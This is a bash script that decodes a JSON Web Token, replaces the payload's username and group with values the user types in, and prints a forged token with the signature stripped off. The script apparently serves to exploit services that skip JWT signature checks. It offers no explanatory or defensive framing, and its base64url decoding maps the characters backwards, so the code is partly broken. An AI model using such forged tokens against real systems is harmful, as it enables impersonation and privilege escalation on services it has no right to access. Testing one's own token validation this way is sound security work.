#!/bin/bash

# Function to decode Base64 URL
base64url_decode() {
  echo "$1" | tr '_-' '/+' | base64 -d
}

# Function to encode Base64 URL (safe for JWT)
base64url_encode() {
  echo -n "$1" | base64 | tr -d '\n' | tr '/+' '_-' | tr -d '='
}

# Ensure a token is provided as a command line argument
if [ -z "$1" ]; then
  echo "Usage: $0 <JWT_TOKEN>"
  exit 1
fi

# Get the JWT token from the command line argument
TOKEN=$1

# Split the JWT into its three parts (Header, Payload, Signature)
HEADER=$(echo $TOKEN | cut -d '.' -f 1)
PAYLOAD=$(echo $TOKEN | cut -d '.' -f 2)
SIGNATURE=$(echo $TOKEN | cut -d '.' -f 3)

# Decode the header to see the algorithm used
DECODED_HEADER=$(base64url_decode $HEADER)
echo "Decoded Header: $DECODED_HEADER"

# Extract the algorithm (alg) from the decoded header
ALGORITHM=$(echo $DECODED_HEADER | jq -r '.alg')
echo "Signing Algorithm: $ALGORITHM"

# Decode the payload to see the user's information
DECODED_PAYLOAD=$(base64url_decode $PAYLOAD)
echo "Decoded Payload: $DECODED_PAYLOAD"

# Ask the user for new username and group
read -p "Enter new username: " NEW_USERNAME
read -p "Enter new group: " NEW_GROUP

# Modify the payload with the user input
MODIFIED_PAYLOAD=$(echo $DECODED_PAYLOAD | jq --arg username "$NEW_USERNAME" --arg group "$NEW_GROUP" \
  '.username = $username | .group = $group')

# Encode the modified payload to Base64 URL
MODIFIED_PAYLOAD_ENCODED=$(base64url_encode "$MODIFIED_PAYLOAD")
echo "Modified Payload: $MODIFIED_PAYLOAD"
echo "Encoded Payload: $MODIFIED_PAYLOAD_ENCODED"

# Combine the new header and payload to form a JWT without a valid signature
FINAL_JWT="${HEADER}.${MODIFIED_PAYLOAD_ENCODED}"
echo "Final JWT: $FINAL_JWT"


